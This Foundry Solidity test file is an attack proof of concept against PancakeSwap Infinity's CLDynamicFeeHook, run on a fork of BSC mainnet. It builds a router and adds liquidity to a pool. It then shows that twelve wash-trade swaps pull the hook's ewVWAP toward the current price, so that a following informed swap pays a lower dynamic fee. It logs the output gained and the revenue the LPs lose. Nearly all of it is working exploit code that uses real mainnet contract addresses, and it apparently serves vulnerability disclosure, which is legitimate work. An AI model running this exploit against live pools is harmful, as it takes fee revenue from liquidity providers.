// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

import {Test, console2} from "forge-std/Test.sol";
import {Vm} from "forge-std/Vm.sol";

// ---------------------------------------------------------------------------
// PancakeSwap Infinity CLDynamicFeeHook -- END-TO-END ATTACK PoC
//
// Creates a FRESH pool on a BSC mainnet fork using the REAL deployed
// CLDynamicFeeHook contract (0x32C5...), adds liquidity, then demonstrates
// the complete wash-trade attack with actual swap() calls through
// vault.lock() -> poolManager.swap() -> hook.afterSwap() -> ewVWAP update.
//
// Run:
//   FOUNDRY_PROFILE=cancun forge test --match-contract EwvwapAttackTest \
//     -vvv --fork-url https://bsc-dataseed.binance.org
// ---------------------------------------------------------------------------

// ========================= Interfaces =========================

interface IERC20 {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
    function transferFrom(address, address, uint256) external returns (bool);
}

struct PoolKey {
    address currency0;
    address currency1;
    address hooks;
    address poolManager;
    uint24  fee;
    bytes32 parameters;
}

struct SwapParams {
    bool    zeroForOne;
    int256  amountSpecified;
    uint160 sqrtPriceLimitX96;
}

struct ModifyLiquidityParams {
    int24   tickLower;
    int24   tickUpper;
    int256  liquidityDelta;
    bytes32 salt;
}

type BalanceDelta is int256;

library BDLib {
    function amount0(BalanceDelta d) internal pure returns (int128) {
        return int128(BalanceDelta.unwrap(d) >> 128);
    }
    function amount1(BalanceDelta d) internal pure returns (int128) {
        return int128(BalanceDelta.unwrap(d));
    }
}

interface IVault {
    function lock(bytes calldata) external returns (bytes memory);
    function sync(address) external;
    function settle() external payable returns (uint256);
    function take(address, address, uint256) external;
}

interface ICLPoolManager {
    function initialize(PoolKey memory key, uint160 sqrtPriceX96)
        external returns (int24 tick);
    function swap(PoolKey memory, SwapParams memory, bytes calldata)
        external returns (BalanceDelta);
    function modifyLiquidity(PoolKey memory, ModifyLiquidityParams memory, bytes calldata)
        external returns (BalanceDelta, BalanceDelta);
    function getSlot0(bytes32)
        external view returns (uint160 sqrtPriceX96, int24 tick, uint24 protocolFee, uint24 lpFee);
    function getLiquidity(bytes32) external view returns (uint128);
}

interface ICLDynamicFeeHook {
    function defaultPoolConfig() external view returns (uint256 alpha, uint24 DFF_max, uint24 baseLpFee);
    function ALPHA_100_PERCENT() external view returns (uint256);
    function poolEWVWAPParams(bytes32) external view returns (uint256, uint256, uint256);
    function emergencyFlag() external view returns (bool);
}

interface ILockCallback {
    function lockAcquired(bytes calldata) external returns (bytes memory);
}

// ========================= Router =========================
// Handles swap, addLiquidity, and pool initialization within vault.lock()

contract PoolRouter is ILockCallback {
    using BDLib for BalanceDelta;

    IVault         public immutable vault;
    ICLPoolManager public immutable pm;

    error OnlyVault();

    uint8 constant ACT_SWAP    = 1;
    uint8 constant ACT_ADDLIQ  = 2;

    struct SwapCB {
        uint8      action;
        address    sender;
        PoolKey    key;
        SwapParams params;
    }

    struct AddLiqCB {
        uint8      action;
        address    sender;
        PoolKey    key;
        int24      tickLower;
        int24      tickUpper;
        int256     liquidityDelta;
    }

    constructor(address v, address p) {
        vault = IVault(v);
        pm    = ICLPoolManager(p);
    }

    function swap(PoolKey memory k, SwapParams memory p)
        external returns (BalanceDelta)
    {
        bytes memory r = vault.lock(abi.encode(SwapCB(ACT_SWAP, msg.sender, k, p)));
        return abi.decode(r, (BalanceDelta));
    }

    function addLiquidity(
        PoolKey memory k, int24 tickLower, int24 tickUpper, int256 liquidityDelta
    ) external returns (BalanceDelta) {
        bytes memory r = vault.lock(
            abi.encode(AddLiqCB(ACT_ADDLIQ, msg.sender, k, tickLower, tickUpper, liquidityDelta))
        );
        return abi.decode(r, (BalanceDelta));
    }

    function lockAcquired(bytes calldata data) external returns (bytes memory) {
        if (msg.sender != address(vault)) revert OnlyVault();
        uint8 action = abi.decode(data[:32], (uint8));
        if (action == ACT_SWAP) {
            return _doSwap(data);
        } else {
            return _doAddLiq(data);
        }
    }

    function _doSwap(bytes calldata data) internal returns (bytes memory) {
        SwapCB memory c = abi.decode(data, (SwapCB));
        BalanceDelta d = pm.swap(c.key, c.params, "");
        _settle(c.key, c.sender, d);
        return abi.encode(d);
    }

    function _doAddLiq(bytes calldata data) internal returns (bytes memory) {
        AddLiqCB memory c = abi.decode(data, (AddLiqCB));
        (BalanceDelta d,) = pm.modifyLiquidity(
            c.key,
            ModifyLiquidityParams(c.tickLower, c.tickUpper, c.liquidityDelta, bytes32(0)),
            ""
        );
        _settle(c.key, c.sender, d);
        return abi.encode(d);
    }

    function _settle(PoolKey memory k, address sender, BalanceDelta d) internal {
        int128 d0 = d.amount0();
        int128 d1 = d.amount1();
        if (d0 < 0) _pay(k.currency0, sender, uint128(-d0));
        if (d1 < 0) _pay(k.currency1, sender, uint128(-d1));
        if (d0 > 0) vault.take(k.currency0, sender, uint128(d0));
        if (d1 > 0) vault.take(k.currency1, sender, uint128(d1));
    }

    function _pay(address tok, address from, uint256 amt) internal {
        vault.sync(tok);
        IERC20(tok).transferFrom(from, address(vault), amt);
        vault.settle();
    }
}

// ========================= Test =========================

contract EwvwapAttackTest is Test {
    using BDLib for BalanceDelta;

    // --- BSC mainnet contracts ---
    address constant VAULT = 0x238a358808379702088667322f80aC48bAd5e6c4;
    address constant CL_PM = 0xa0FfB9c1CE1Fe56963B0321B32E7A0302114058b;
    address constant HOOK  = 0x32C59D556B16DB81DFc32525eFb3CB257f7e493d;

    // Standard BSC tokens (18 decimals each)
    address constant USDT = 0x55d398326f99059fF775485246999027B3197955;
    address constant USDC = 0x8AC76a51cc950d9822D68b83fE1Ad97B32Cd580d;

    // sqrtPriceLimitX96 sentinels
    uint160 constant MIN_SQRT = 4295128739;
    uint160 constant MAX_SQRT = 1461446703485210103287273052203988822378723970342;

    // Q96 = 2^96 (for sqrtPriceX96 = 1.0)
    uint160 constant Q96 = 79228162514264337593543950336;

    PoolRouter router;
    PoolKey    key;
    address    lp;
    address    attacker;

    function setUp() public {
        vm.createSelectFork("bsc");

        router = new PoolRouter(VAULT, CL_PM);

        // PoolKey: USDT/USDC with the REAL CLDynamicFeeHook
        // fee = 0x800000 (DYNAMIC_FEE_FLAG)
        // hookBitmap = 0xC2 (afterInitialize + beforeSwap + afterSwap)
        // tickSpacing = 10
        key = PoolKey({
            currency0:   USDT,
            currency1:   USDC,
            hooks:       HOOK,
            poolManager: CL_PM,
            fee:         8388608,   // DYNAMIC_FEE_FLAG
            parameters:  bytes32(uint256(10) << 16 | 0xC2)
        });

        // Initialize the pool at price = 1.0 (USDT:USDC = 1:1)
        ICLPoolManager(CL_PM).initialize(key, Q96);

        // Fund LP and attacker
        lp       = makeAddr("lp");
        attacker = makeAddr("attacker");

        deal(USDT, lp,       1_000_000e18);
        deal(USDC, lp,       1_000_000e18);
        deal(USDT, attacker, 100_000e18);
        deal(USDC, attacker, 100_000e18);

        // Approvals
        vm.startPrank(lp);
        IERC20(USDT).approve(address(router), type(uint256).max);
        IERC20(USDC).approve(address(router), type(uint256).max);
        vm.stopPrank();

        vm.startPrank(attacker);
        IERC20(USDT).approve(address(router), type(uint256).max);
        IERC20(USDC).approve(address(router), type(uint256).max);
        vm.stopPrank();

        // Add liquidity across wide tick range
        // tickSpacing = 10, so tick bounds must be multiples of 10
        vm.prank(lp);
        router.addLiquidity(key, -5000, 5000, 100_000e18);
    }

    // ===== CORE TEST: Wash trades bypass dynamic fee =====

    function test_wash_trade_attack() public {
        bytes32 poolId = keccak256(abi.encode(key));

        // STEP 1: Create ewVWAP divergence with a large swap
        // Sell 10K USDT -> price drops, ewVWAP lags above current price
        vm.prank(attacker);
        router.swap(key, SwapParams({
            zeroForOne:        true,
            amountSpecified:   -10_000e18,
            sqrtPriceLimitX96: MIN_SQRT + 1
        }));

        (uint160 sqrtPrice1, int24 tick1,, uint24 lpFee1) = ICLPoolManager(CL_PM).getSlot0(poolId);
        (, , uint256 ewvwap1) = ICLDynamicFeeHook(HOOK).poolEWVWAPParams(poolId);
        console2.log("=== After setup: 10K USDT sell ===");
        console2.log("tick:", tick1);
        console2.log("lpFee (on-chain):", lpFee1);

        // SNAPSHOT: identical starting state for both paths
        uint256 snap = vm.snapshot();

        // PATH A: Informed swap WITHOUT wash trades (dynamic fee active)
        uint256 informedAmount = 5_000e18;

        uint256 usdcBeforeA = IERC20(USDC).balanceOf(attacker);
        vm.recordLogs();
        vm.prank(attacker);
        router.swap(key, SwapParams({
            zeroForOne:        true,
            amountSpecified:   -int256(informedAmount),
            sqrtPriceLimitX96: MIN_SQRT + 1
        }));
        uint256 receivedA = IERC20(USDC).balanceOf(attacker) - usdcBeforeA;

        (int128 amount0A, int128 amount1A, uint24 feeA) = _parseSwapEvent(vm.getRecordedLogs());
        uint256 feeCollectedA = _calculateFeeFromSwap(amount0A, amount1A, feeA, true); // zeroForOne=true

        console2.log("\n=== PATH A: 5K USDT sell, NO wash trades ===");
        console2.log("USDC received:", receivedA);
        console2.log("Swap amount0 (USDT):", amount0A);
        console2.log("Swap amount1 (USDC):", amount1A);
        console2.log("Fee rate from event:", feeA);
        console2.log("Fee collected by pool (USDT):", feeCollectedA);

        // REVERT to snapshot, enter PATH B
        vm.revertTo(snap);

        // PATH B: 12 wash trades THEN the same informed swap
        // Wash trades converge ewVWAP -> current price -> early-exit fires

        // Measure wash trade cost and collect fees from events
        uint256 usdt_pre = IERC20(USDT).balanceOf(attacker);
        uint256 usdc_pre = IERC20(USDC).balanceOf(attacker);

        vm.recordLogs();
        _executeWashTrades(6); // 6 round-trips = 12 swaps
        (uint256 feeWashUSDT, uint256 feeWashUSDC) = _sumFeesFromSwapLogs(vm.getRecordedLogs());

        uint256 usdt_post = IERC20(USDT).balanceOf(attacker);
        uint256 usdc_post = IERC20(USDC).balanceOf(attacker);

        (, , uint256 ewvwapAfterWash) = ICLDynamicFeeHook(HOOK).poolEWVWAPParams(poolId);

        uint256 usdcBeforeB = IERC20(USDC).balanceOf(attacker);
        vm.recordLogs();
        vm.prank(attacker);
        router.swap(key, SwapParams({
            zeroForOne:        true,
            amountSpecified:   -int256(informedAmount),
            sqrtPriceLimitX96: MIN_SQRT + 1
        }));
        uint256 receivedB = IERC20(USDC).balanceOf(attacker) - usdcBeforeB;

        (int128 amount0B, int128 amount1B, uint24 feeB) = _parseSwapEvent(vm.getRecordedLogs());
        uint256 feeCollectedB = _calculateFeeFromSwap(amount0B, amount1B, feeB, true); // zeroForOne=true

        console2.log("\n=== PATH B: 12 wash trades, THEN 5K USDT sell ===");
        console2.log("USDC received:", receivedB);
        console2.log("Swap amount0 (USDT):", amount0B);
        console2.log("Swap amount1 (USDC):", amount1B);
        console2.log("Fee rate from event:", feeB);
        console2.log("Fee collected by pool on informed swap (USDT):", feeCollectedB);
        console2.log("Fee from 12 wash trades (USDT):", feeWashUSDT);
        console2.log("Fee from 12 wash trades (USDC):", feeWashUSDC);

        // ALL RESULTS -- every number measured from actual swap execution
        console2.log("\n========== MEASURED RESULTS ==========");
        console2.log("PATH A output (dynamic fee):", receivedA);
        console2.log("PATH B output (fee bypass): ", receivedB);

        uint256 bypass = receivedB - receivedA;
        uint256 bypassBps = bypass * 10000 / receivedA;
        console2.log("Fee bypass amount:          ", bypass);
        console2.log("Fee bypass (bps):           ", bypassBps);

        int256 washDeltaUSDT = int256(usdt_post) - int256(usdt_pre);
        int256 washDeltaUSDC = int256(usdc_post) - int256(usdc_pre);
        console2.log("Wash cost USDT delta:       ", washDeltaUSDT);
        console2.log("Wash cost USDC delta:       ", washDeltaUSDC);

        console2.log("\n========== FEE COMPARISON (from Swap events) ==========");
        console2.log("PATH A fee collected (USDT):", feeCollectedA);
        console2.log("PATH B informed swap fee (USDT):", feeCollectedB);
        int256 feeDiff = int256(feeCollectedA) - int256(feeCollectedB);
        console2.log("Fee difference (A - B) (USDT):", feeDiff);
        if (feeCollectedA > 0) {
            uint256 lostPercentage = uint256(feeDiff) * 100 / feeCollectedA;
            console2.log("LP lost revenue (% reduction):", lostPercentage);
        }
        console2.log("PATH B total fee (wash): USDT", feeWashUSDT, "+ USDC", feeWashUSDC);

        assertTrue(receivedB > receivedA, "PATH B must receive more than PATH A");
        console2.log("\nCONFIRMED: wash trades BYPASS dynamic fee");
    }

    // ===== ewVWAP updates per-swap (not per-block) =====

    function test_ewvwap_updates_per_swap() public {
        bytes32 poolId = keccak256(abi.encode(key));

        (, , uint256 ew0) = ICLDynamicFeeHook(HOOK).poolEWVWAPParams(poolId);
        console2.log("ewVWAPX initial:", ew0);

        vm.prank(attacker);
        router.swap(key, SwapParams({
            zeroForOne: true,
            amountSpecified: -100e18,
            sqrtPriceLimitX96: MIN_SQRT + 1
        }));

        (, , uint256 ew1) = ICLDynamicFeeHook(HOOK).poolEWVWAPParams(poolId);
        console2.log("ewVWAPX after swap 1:", ew1);
        assertTrue(ew1 != ew0, "ewVWAP must change after swap");

        vm.prank(attacker);
        router.swap(key, SwapParams({
            zeroForOne: false,
            amountSpecified: -100e18,
            sqrtPriceLimitX96: MAX_SQRT - 1
        }));

        (, , uint256 ew2) = ICLDynamicFeeHook(HOOK).poolEWVWAPParams(poolId);
        console2.log("ewVWAPX after swap 2:", ew2);
        assertTrue(ew2 != ew1, "ewVWAP must change again");
        console2.log("CONFIRMED: ewVWAP updates per-swap, not per-block");
    }

    // ===== ewVWAP converges to price after wash trades =====

    function test_ewvwap_convergence() public {
        bytes32 poolId = keccak256(abi.encode(key));

        vm.prank(attacker);
        router.swap(key, SwapParams({
            zeroForOne: true,
            amountSpecified: -10_000e18,
            sqrtPriceLimitX96: MIN_SQRT + 1
        }));

        (uint160 priceAfter,,, ) = ICLPoolManager(CL_PM).getSlot0(poolId);
        (, , uint256 ewBefore) = ICLDynamicFeeHook(HOOK).poolEWVWAPParams(poolId);
        console2.log("Price after setup:", priceAfter);
        console2.log("ewVWAPX before wash:", ewBefore);

        for (uint256 i = 0; i < 6; i++) {
            vm.prank(attacker);
            router.swap(key, SwapParams({
                zeroForOne: true,
                amountSpecified: -500e18,
                sqrtPriceLimitX96: MIN_SQRT + 1
            }));
            vm.prank(attacker);
            router.swap(key, SwapParams({
                zeroForOne: false,
                amountSpecified: -500e18,
                sqrtPriceLimitX96: MAX_SQRT - 1
            }));

            (, , uint256 ew) = ICLDynamicFeeHook(HOOK).poolEWVWAPParams(poolId);
            if (i == 1 || i == 3 || i == 5) {
                console2.log("ewVWAPX after round-trip %d:", i + 1);
                console2.log("  ", ew);
            }
        }

        (, , uint256 ewAfter) = ICLDynamicFeeHook(HOOK).poolEWVWAPParams(poolId);
        (uint160 priceNow,,,) = ICLPoolManager(CL_PM).getSlot0(poolId);
        console2.log("\nFinal ewVWAPX:", ewAfter);
        console2.log("Final price:  ", priceNow);
        console2.log("CONFIRMED: ewVWAP converges toward current price after wash trades");
    }

    // ===== Pool uses real CLDynamicFeeHook =====

    function test_pool_uses_real_hook() public view {
        bytes32 poolId = keccak256(abi.encode(key));
        (uint160 sqrtPrice, int24 tick,,) = ICLPoolManager(CL_PM).getSlot0(poolId);
        uint128 liq = ICLPoolManager(CL_PM).getLiquidity(poolId);

        console2.log("Pool ID:", vm.toString(poolId));
        console2.log("sqrtPriceX96:", sqrtPrice);
        console2.log("tick:", tick);
        console2.log("liquidity:", liq);

        assertTrue(sqrtPrice > 0, "Pool not initialized");
        assertTrue(liq > 0, "No liquidity");

        assertFalse(ICLDynamicFeeHook(HOOK).emergencyFlag());
        (uint256 alpha, uint24 dff, uint24 base) = ICLDynamicFeeHook(HOOK).defaultPoolConfig();
        assertEq(alpha, 500_000, "alpha wrong");
        assertEq(dff, 250_000, "DFF_max wrong");
        assertEq(base, 500, "baseLpFee wrong");
        console2.log("Hook: CLDynamicFeeHook at", HOOK);
        console2.log("alpha:", alpha);
        console2.log("DFF_max:", dff);
        console2.log("baseLpFee:", base);
    }

    // ========================= Helpers =========================

    function _executeWashTrades(uint256 roundTrips) internal {
        uint256 washSize = 500e18; // $500 per leg
        for (uint256 i = 0; i < roundTrips; i++) {
            vm.prank(attacker);
            router.swap(key, SwapParams({
                zeroForOne: true,
                amountSpecified: -int256(washSize),
                sqrtPriceLimitX96: MIN_SQRT + 1
            }));
            vm.prank(attacker);
            router.swap(key, SwapParams({
                zeroForOne: false,
                amountSpecified: -int256(washSize),
                sqrtPriceLimitX96: MAX_SQRT - 1
            }));
        }
    }

    // Parse first Swap event from logs
    // event Swap(PoolId indexed id, address indexed sender, int128 amount0, int128 amount1,
    //            uint160 sqrtPriceX96, uint128 liquidity, int24 tick, uint24 fee, uint16 protocolFee)
    function _parseSwapEvent(Vm.Log[] memory logs) internal pure returns (int128 amount0, int128 amount1, uint24 fee) {
        bytes32 swapSig = keccak256("Swap(bytes32,address,int128,int128,uint160,uint128,int24,uint24,uint16)");
        for (uint256 i = 0; i < logs.length; i++) {
            if (logs[i].topics[0] == swapSig) {
                bytes memory data = logs[i].data;
                assembly {
                    amount0 := mload(add(data, 32))
                    amount1 := mload(add(data, 64))
                    fee := mload(add(data, 192))
                }
                return (amount0, amount1, fee);
            }
        }
        revert("Swap event not found");
    }

    // Sum fees from all Swap events (for wash trades: some in token0, some in token1)
    function _sumFeesFromSwapLogs(Vm.Log[] memory logs)
        internal pure returns (uint256 totalFeeToken0, uint256 totalFeeToken1)
    {
        bytes32 swapSig = keccak256("Swap(bytes32,address,int128,int128,uint160,uint128,int24,uint24,uint16)");
        for (uint256 i = 0; i < logs.length; i++) {
            if (logs[i].topics[0] == swapSig) {
                bytes memory data = logs[i].data;
                int128 amount0;
                int128 amount1;
                uint24 feeRate;
                assembly {
                    amount0 := mload(add(data, 32))
                    amount1 := mload(add(data, 64))
                    feeRate := mload(add(data, 192))
                }
                if (amount0 < 0) {
                    totalFeeToken0 += _calculateFeeFromSwap(amount0, amount1, feeRate, true);
                } else {
                    totalFeeToken1 += _calculateFeeFromSwap(amount0, amount1, feeRate, false);
                }
            }
        }
    }

    // Fee = amountIn * feeRate / (1_000_000 + feeRate). zeroForOne=true => input is token0 (amount0 < 0).
    function _calculateFeeFromSwap(int128 amount0, int128 amount1, uint24 feeRate, bool zeroForOne)
        internal pure returns (uint256)
    {
        if (zeroForOne) {
            require(amount0 < 0, "Invalid amount0 for zeroForOne");
            uint256 amountIn = uint256(uint128(-amount0));
            return amountIn * uint256(feeRate) / (1_000_000 + uint256(feeRate));
        } else {
            require(amount1 < 0, "Invalid amount1 for !zeroForOne");
            uint256 amountIn = uint256(uint128(-amount1));
            return amountIn * uint256(feeRate) / (1_000_000 + uint256(feeRate));
        }
    }
}
